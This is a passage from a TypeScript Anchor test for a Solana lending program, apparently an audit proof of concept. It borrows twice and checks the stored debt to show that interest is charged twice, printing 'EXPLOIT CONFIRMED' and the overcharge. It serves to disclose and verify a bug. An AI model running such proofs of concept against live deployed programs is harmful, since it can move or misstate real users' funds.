      const testUserEthAccount = await createAccount(
        provider.connection,
        testUser,
        ethMint,
        testUser.publicKey,
      );
      await mintTo(
        provider.connection,
        admin,
        usdcMint,
        testUserUsdcAccount,
        admin,
        1000 * 1e6,
      );
      await mintTo(
        provider.connection,
        admin,
        ethMint,
        testUserEthAccount,
        admin,
        10 * 1e9,
      );

      const [testUserDeposit] = PublicKey.findProgramAddressSync(
        [
          Buffer.from("user_deposit"),
          testUser.publicKey.toBuffer(),
          new anchor.BN(1).toArrayLike(Buffer, "le", 8),
          usdcMint.toBuffer(),
          ethMint.toBuffer(),
        ],
        program.programId,
      );

      await program.methods
        .initializeUserDeposit(new anchor.BN(1))
        .accounts({
          userDeposit: testUserDeposit,
          market,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          user: testUser.publicKey,
          systemProgram: SystemProgram.programId,
        })
        .signers([testUser])
        .rpc();

      console.log("Step 1: User borrows 1000 USDC initially...");
      const initialBorrow = 1000 * 1e6;
      const initialCollateral = Math.floor(1 * 1e9);

      await program.methods
        .borrow(
          new anchor.BN(1),
          new anchor.BN(initialCollateral),
          new anchor.BN(initialBorrow),
        )
        .accounts({
          market,
          supplyVault,
          collateralVault,
          userDeposit: testUserDeposit,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          userSupplyAccount: testUserUsdcAccount,
          userCollateralAccount: testUserEthAccount,
          user: testUser.publicKey,
          collateralOracle: ethOracle,
          borrowOracle: usdcOracle,
          tokenProgram: TOKEN_PROGRAM_ID,
        })
        .signers([testUser])
        .rpc();

      let depositState =
        await program.account.userDeposit.fetch(testUserDeposit);
      const firstBorrowAmount = depositState.borrowedAmount.toNumber();
      const firstSlot = depositState.lastUpdateSlot.toNumber();
      console.log(
        `  ✓ Initial borrowed amount: ${firstBorrowAmount / 1e6} USDC`,
      );
      console.log(`  ✓ Slot: ${firstSlot}\n`);

      // Wait for some slots to pass (simulate time)
      console.log("Step 2: Waiting for slots to pass (simulating time)...");
      await new Promise((resolve) => setTimeout(resolve, 2000)); // Wait 2 seconds

      console.log("Step 3: User borrows additional 100 USDC...");
      console.log(
        "  🚨 Interest will be calculated and applied TWICE due to bug!\n",
      );

      const additionalBorrow = 100 * 1e6;
      await program.methods
        .borrow(
          new anchor.BN(1),
          new anchor.BN(0),
          new anchor.BN(additionalBorrow),
        )
        .accounts({
          market,
          supplyVault,
          collateralVault,
          userDeposit: testUserDeposit,
          supplyMint: usdcMint,
          collateralMint: ethMint,
          userSupplyAccount: testUserUsdcAccount,
          userCollateralAccount: testUserEthAccount,
          user: testUser.publicKey,
          collateralOracle: ethOracle,
          borrowOracle: usdcOracle,
          tokenProgram: TOKEN_PROGRAM_ID,
        })
        .signers([testUser])
        .rpc();

      depositState = await program.account.userDeposit.fetch(testUserDeposit);
      const secondBorrowAmount = depositState.borrowedAmount.toNumber();
      const secondSlot = depositState.lastUpdateSlot.toNumber();

      const slotsElapsed = secondSlot - firstSlot;
      const expectedInterestSingle = Math.floor(
        (firstBorrowAmount * 25 * slotsElapsed) / 1_000_000_000,
      );
      const expectedTotalSingle =
        firstBorrowAmount + expectedInterestSingle + additionalBorrow;
      const expectedTotalDouble =
        firstBorrowAmount + expectedInterestSingle * 2 + additionalBorrow;

      const actualIncrease = secondBorrowAmount - firstBorrowAmount;
      const interestCharged = actualIncrease - additionalBorrow;

      console.log("📊 INTEREST CALCULATION ANALYSIS:");
      console.log(`  Slots elapsed: ${slotsElapsed}`);
      console.log(
        `  Expected interest (single): ${expectedInterestSingle / 1e6} USDC`,
      );
      console.log(
        `  Expected interest (double): ${(expectedInterestSingle * 2) / 1e6} USDC`,
      );
      console.log(`  Actual interest charged: ${interestCharged / 1e6} USDC`);
      console.log(
        `  Expected total (single): ${expectedTotalSingle / 1e6} USDC`,
      );
      console.log(
        `  Expected total (double): ${expectedTotalDouble / 1e6} USDC`,
      );
      console.log(`  Actual total: ${secondBorrowAmount / 1e6} USDC`);

      if (
        Math.abs(secondBorrowAmount - expectedTotalDouble) <
        Math.abs(secondBorrowAmount - expectedTotalSingle)
      ) {
        console.log("\n💥 EXPLOIT CONFIRMED!");
        console.log(`  ✓ Interest was applied TWICE`);
        console.log(
          `  ✓ User paid ${(expectedInterestSingle * 2) / 1e6} USDC instead of ${expectedInterestSingle / 1e6} USDC`,
        );
        console.log(
          `  ✓ Overcharge: ${expectedInterestSingle / 1e6} USDC (100% extra)`,
        );
        console.log(
          `\nIMPACT: All borrowers pay double interest, protocol profits unfairly!`,
        );
      } else {
        console.log(
          "\n❌ Double interest not detected (may be patched or slots too small)",
        );
      }
    });
  });
});
